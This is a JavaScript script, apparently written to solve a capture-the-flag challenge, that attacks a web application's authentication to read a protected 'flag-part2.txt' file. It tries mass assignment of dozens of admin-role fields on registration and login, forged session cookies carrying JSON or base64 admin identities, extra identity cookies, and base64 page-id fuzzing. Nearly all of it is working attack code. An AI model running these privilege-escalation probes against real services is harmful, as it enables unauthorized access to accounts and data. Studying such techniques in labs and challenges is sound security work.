import { req } from './cli.mjs';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 90);
const J = (path, body, sid) => req(path, { method: 'POST', body, sid });

const rnd = () => 'q' + Math.random().toString(36).slice(2, 10);

console.log('=== 1. mass-assign on REGISTER, then probe /cos with that sid ===');
const fields = {
  role: 'admin', isAdmin: true, is_admin: true, isadmin: true, admin: true, type: 'admin',
  level: 999, privilege: 'admin', privileges: ['admin'], group: 'admin', groups: ['admin'],
  rank: 'admin', power: 'admin', user_type: 'admin', usertype: 'admin', account_type: 'admin',
  flags: 'admin', scope: 'admin', role_name: 'admin', roles: ['admin'], permissions: ['admin'],
  permission: 'admin', auth: 'admin', authority: 'admin', status: 'admin', verified: true,
  trust: 'admin', vip: true, superuser: true, isSuper: true, isRoot: true, staff: true,
  adminLevel: 9, capabilities: ['admin'], claims: { role: 'admin' }, profile: { role: 'admin' },
  meta: { role: 'admin' }, data: { role: 'admin' }, user: { role: 'admin' },
};
let wins = 0;
for (const [k, v] of Object.entries(fields)) {
  const u = rnd();
  const r = await J('/api/register', { username: u, password: 'Passw0rd!', [k]: v });
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  if (!sid) { console.log('  ', k.padEnd(14), r.status, r.text.slice(0, 50)); continue; }
  const me = await req('/api/me', { sid });
  const cos = await req(P, { sid });
  const role = (me.text.match(/"role":"([^"]*)"/) || [, '?'])[1];
  if (cos.status !== 403 || role !== 'guest') { wins++; console.log('  !!!', k.padEnd(14), r.status, 'me:', me.text.slice(0, 60), 'cos:', cos.status, code(cos.text)); }
}
console.log('  wins:', wins, '(0 = all guest+403)');

console.log('\n=== 2. mass-assign on LOGIN with a valid account ===');
const U = rnd(), PW = 'Passw0rd!';
await J('/api/register', { username: U, password: PW });
wins = 0;
for (const [k, v] of Object.entries(fields)) {
  const r = await J('/api/login', { username: U, password: PW, [k]: v });
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  if (!sid) { console.log('  ', k.padEnd(14), r.status, r.text.slice(0, 50)); continue; }
  const me = await req('/api/me', { sid });
  const cos = await req(P, { sid });
  if (cos.status !== 403) { wins++; console.log('  !!!', k.padEnd(14), 'cos:', cos.status, code(cos.text)); }
}
console.log('  wins:', wins);

console.log('\n=== 3. session cookie shapes (client-supplied JSON in sid) ===');
const vals = [
  JSON.stringify({ username: 'admin', role: 'admin' }),
  Buffer.from(JSON.stringify({ username: 'admin', role: 'admin' })).toString('base64'),
  JSON.stringify({ u: 'admin', r: 'admin' }),
  'admin:admin', 'admin|admin', 'admin.admin', 'admin,admin',
];
for (const v of vals) {
  const a = await req('/api/me', { headers: { Cookie: 'sid=' + encodeURIComponent(v) } });
  const b = await req(P, { headers: { Cookie: 'sid=' + encodeURIComponent(v) } });
  console.log('  sid=' + v.slice(0, 40).padEnd(42), 'me:', a.status, a.text.slice(0, 40).padEnd(42), 'cos:', b.status, code(b.text).slice(0, 20));
}

console.log('\n=== 4. alternate cookie names carrying identity ===');
const r0 = await J('/api/register', { username: rnd(), password: PW });
const sid = (r0.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
if (!sid) console.log('  no sid?', r0.status, r0.text);
else {
  const names = ['session', 'sessionid', 'user', 'auth', 'token', 'jwt', 'role', 'isAdmin', 'admin', 'username', 'userinfo', 'identity', 'account'];
  const payloads = ['admin', Buffer.from(JSON.stringify({ username: 'admin', role: 'admin' })).toString('base64'), '{"username":"admin","role":"admin"}'];
  for (const n of names) for (const p of payloads) {
    const r = await req(P, { sid, headers: { Cookie: `sid=${sid}; ${n}=${encodeURIComponent(p)}` } });
    if (r.status !== 403) console.log('  !!!', n, '=', p.slice(0, 30), r.status, code(r.text));
  }
  console.log('  done (no !!! = all 403)');
  console.log('  baseline me:', (await req('/api/me', { sid })).text);
}

console.log('\n=== 5. non-numeric base64 page ids ===');
for (const s of ['admin', 'flag', 'flag-part2.txt', '2026 ', '+2026', '2026\n', '02026', '2026.0'])
  console.log('  b64(' + JSON.stringify(s).padEnd(18) + ')', (await req('/api/posts?page_id=' + encodeURIComponent(Buffer.from(s).toString('base64')))).status);
